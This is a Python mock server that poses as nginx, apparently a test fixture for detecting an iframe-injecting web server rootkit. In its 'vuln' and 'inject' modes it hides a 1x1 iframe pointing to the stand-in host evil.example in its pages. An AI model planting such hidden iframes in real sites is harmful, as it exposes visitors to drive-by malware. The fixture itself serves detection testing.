#!/usr/bin/env python3
"""nginx with an optional iframe-injecting rootkit (no CVE).

ROOTKIT_MODE
  vuln      malformed requests (a header line without a colon) get a 400 page from "nginx" holding an injected iframe
  patched   the same requests get nginx's plain 400 page
  inject    every reply carries the iframe, but a well-formed request is answered 200 (the 400 condition keeps it clean)
"""
import os
from http.server import BaseHTTPRequestHandler, HTTPServer

from mocklib import serve

MODE = os.environ.get("ROOTKIT_MODE", "patched")
IFRAME = '<iframe src="http://evil.example/x.php" width="1" height="1"></iframe>'


class Handler(BaseHTTPRequestHandler):
    server_version = "nginx"
    sys_version = ""
    protocol_version = "HTTP/1.1"

    def log_message(self, *args):
        pass

    def _send(self, code, body):
        body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(body)
        self.close_connection = True

    def _malformed(self):
        return "hostttt" in self.headers.as_string().lower() or "hostttt" in "".join(self.headers.keys()).lower()

    def do_GET(self):
        inj = IFRAME if MODE in ("vuln", "inject") else ""
        if self._malformed():
            if MODE == "inject":
                self._send(200, "<html>" + inj + "</html>")
            else:
                self._send(400, "<html><head><title>400 Bad Request</title></head><body><center><h1>400 Bad Request</h1></center><hr><center>nginx</center>" + inj + "</body></html>")
        else:
            self._send(200, "<html><body>welcome" + inj + "</body></html>")


if __name__ == "__main__":
    serve(Handler, HTTPServer)
